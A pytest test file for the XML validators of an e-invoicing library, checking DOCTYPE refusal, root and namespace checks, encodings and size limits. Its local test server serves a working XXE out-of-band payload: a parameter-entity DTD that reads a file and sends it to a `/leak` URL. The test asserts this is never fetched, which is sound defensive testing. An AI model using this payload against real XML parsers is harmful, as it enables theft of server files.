"""What the validators accept as input, and what they may call valid."""

from __future__ import annotations

import importlib.util
import subprocess
import sys

import pytest
from lxml import etree

from mcp_einvoicing_core.schematron import (
    SaxonSchematronValidator,
    SchematronValidator,
    XSDValidator,
    load_schematron_validator,
)
from mcp_einvoicing_core.schematron_artifacts import en16931_base_schematron_validator
from mcp_einvoicing_core.xml_utils import MAX_XML_BYTES, safe_fromstring

_SAXON = importlib.util.find_spec("saxonche") is not None
saxon_only = pytest.mark.skipif(not _SAXON, reason="saxonche not installed")

# The shape of a compiled Schematron: a fired-rule for the matched context,
# then a finding when the assertion does not hold.
_STYLESHEET = """<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                xmlns:svrl="http://purl.oclc.org/dsdl/svrl"
                version="{version}">
  <xsl:template match="/">
    <svrl:schematron-output>
      <xsl:for-each select="/invoice">
        <svrl:fired-rule context="/invoice"/>
        <xsl:if test="not(total)">
          <svrl:failed-assert id="BR-TOTAL" location="/invoice" flag="fatal">
            <svrl:text>Missing total</svrl:text>
          </svrl:failed-assert>
        </xsl:if>
      </xsl:for-each>
    </svrl:schematron-output>
  </xsl:template>
</xsl:stylesheet>
"""

_BACKENDS = [
    pytest.param(("1.0", SchematronValidator), id="lxml"),
    pytest.param(("2.0", SaxonSchematronValidator), id="saxon", marks=saxon_only),
]


@pytest.fixture(params=_BACKENDS)
def backend(request, tmp_path):
    version, cls = request.param
    path = tmp_path / "rules.xslt"
    path.write_text(_STYLESHEET.format(version=version))
    return path, cls


@pytest.fixture
def validator(backend):
    path, cls = backend
    return cls(path)


def _ids(result):
    return [message.rule_id for message in result.errors]


# Runs in its own process: the XML parser under test may block the interpreter
# while it waits for an answer, so a server thread would never reply.
_SERVER = """
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer

class Recorder(BaseHTTPRequestHandler):
    def do_GET(self):
        with open(sys.argv[1], "a") as log:
            log.write(self.path + "\\n")
        port = self.server.server_address[1]
        self.send_response(200)
        self.end_headers()
        self.wfile.write((
            f'<!ENTITY % file SYSTEM "{sys.argv[2]}">\\n'
            "<!ENTITY % wrap \\"<!ENTITY &#x25; send SYSTEM "
            f"'http://127.0.0.1:{port}/leak?%file;'>\\">\\n"
            "%wrap;\\n%send;\\n"
        ).encode())

    def log_message(self, *args):
        pass

server = HTTPServer(("127.0.0.1", 0), Recorder)
print(server.server_address[1], flush=True)
server.serve_forever()
"""


@pytest.fixture
def listener(tmp_path):
    secret = tmp_path / "secret.txt"
    secret.write_text("TOPSECRET")
    log = tmp_path / "requests.log"
    log.touch()
    process = subprocess.Popen(
        [sys.executable, "-c", _SERVER, str(log), secret.as_uri()],
        stdout=subprocess.PIPE,
        text=True,
    )
    port = int(process.stdout.readline())
    yield port, lambda: log.read_text().splitlines()
    process.terminate()
    process.wait(timeout=10)


class TestDocumentTypeDeclaration:
    def test_external_dtd_is_not_fetched(self, validator, listener):
        port, requests = listener
        document = (
            f'<!DOCTYPE invoice SYSTEM "http://127.0.0.1:{port}/evil.dtd">'
            "<invoice><total>1</total></invoice>"
        ).encode()

        result = validator.validate(document)

        assert requests() == []
        assert not result.is_valid
        assert _ids(result) == ["XML-PARSE"]

    @pytest.mark.parametrize("encoding", ["utf-8", "utf-8-sig", "utf-16", "iso-8859-1"])
    def test_any_declaration_is_refused(self, validator, encoding):
        declared = "utf-8" if encoding == "utf-8-sig" else encoding
        document = (
            f'<?xml version="1.0" encoding="{declared}"?>'
            '<!DOCTYPE invoice [<!ENTITY a "1">]><invoice><total>&a;</total></invoice>'
        ).encode(encoding)

        assert _ids(validator.validate(document)) == ["XML-PARSE"]

    def test_safe_fromstring_refuses_a_declaration(self):
        with pytest.raises(etree.XMLSyntaxError, match="DOCTYPE"):
            safe_fromstring(b"<!DOCTYPE invoice><invoice/>")

    def test_xsd_validator_refuses_a_declaration(self, tmp_path):
        xsd = tmp_path / "s.xsd"
        xsd.write_text(
            '<xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema">'
            '<xs:element name="invoice"/></xs:schema>'
        )

        result = XSDValidator(xsd).validate(b"<!DOCTYPE invoice><invoice/>")

        assert _ids(result) == ["XML-PARSE"]


class TestWrongDocument:
    def test_no_fired_rule_is_not_valid(self, validator):
        result = validator.validate(b"<foo/>")

        assert not result.is_valid
        assert _ids(result) == ["NO-RULE-FIRED"]

    def test_empty_report_is_not_valid(self, tmp_path):
        path = tmp_path / "empty.xslt"
        path.write_text(
            '<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform" version="1.0">'
            '<xsl:output method="text"/><xsl:template match="/"/></xsl:stylesheet>'
        )

        assert not load_schematron_validator(path).validate(b"<foo/>").is_valid

    def test_unexpected_root(self, backend):
        path, cls = backend
        validator = cls(path, expected_roots=["invoice"])

        assert validator.validate(b"<invoice><total>1</total></invoice>").is_valid
        assert _ids(validator.validate(b"<order/>")) == ["UNEXPECTED-ROOT"]

    def test_factory_passes_expected_roots(self, backend):
        path, _ = backend
        validator = load_schematron_validator(path, expected_roots=["{urn:x}invoice"])

        assert _ids(validator.validate(b"<invoice/>")) == ["UNEXPECTED-ROOT"]

    def test_namespace_the_rules_never_mention(self, tmp_path):
        # A generic rule fires on any document and finds nothing wrong.
        path = tmp_path / "generic.xslt"
        path.write_text(
            '<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform" version="1.0"'
            ' xmlns:svrl="http://purl.oclc.org/dsdl/svrl" xmlns:i="urn:x:invoice">'
            '<xsl:template match="/"><svrl:schematron-output><svrl:fired-rule context="*"/>'
            "</svrl:schematron-output></xsl:template></xsl:stylesheet>"
        )
        validator = load_schematron_validator(path)

        assert validator.validate(b'<invoice xmlns="urn:x:invoice"/>').is_valid
        assert _ids(validator.validate(b"<foo/>")) == ["UNEXPECTED-ROOT"]
        assert _ids(validator.validate(b'<order xmlns="urn:x:order"/>')) == ["UNEXPECTED-ROOT"]
        named = load_schematron_validator(path, expected_roots=["{urn:x:order}order"])
        assert named.validate(b'<order xmlns="urn:x:order"/>').is_valid

    @saxon_only
    @pytest.mark.parametrize(
        "document",
        [
            b"<foo/>",
            b'<Order xmlns="urn:oasis:names:specification:ubl:schema:xsd:Order-2"'
            b' xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">'
            b'<cbc:EndpointID schemeID="0088">7300010000001</cbc:EndpointID></Order>',
        ],
        ids=["foo", "order"],
    )
    def test_en16931_rules_refuse_other_documents(self, document):
        result = en16931_base_schematron_validator().validate(document)

        assert not result.is_valid
        assert _ids(result) == ["UNEXPECTED-ROOT"]


class TestEncodingAndSize:
    @pytest.mark.parametrize("encoding", ["utf-8-sig", "utf-16", "iso-8859-1"])
    def test_valid_encodings_are_read(self, validator, encoding):
        declared = "utf-8" if encoding == "utf-8-sig" else encoding
        document = (
            f'<?xml version="1.0" encoding="{declared}"?><invoice><total>é</total></invoice>'
        ).encode(encoding)

        assert validator.validate(document).is_valid

    def test_oversized_document_is_a_finding(self, validator):
        document = b"<invoice>" + b" " * MAX_XML_BYTES + b"</invoice>"

        assert _ids(validator.validate(document)) == ["XML-PARSE"]

    def test_large_text_node_is_read(self, validator):
        # An attachment in base64 is one text node and can exceed 10 MB.
        document = b"<invoice><total>" + b"A" * 11_000_000 + b"</total></invoice>"

        assert validator.validate(document).is_valid
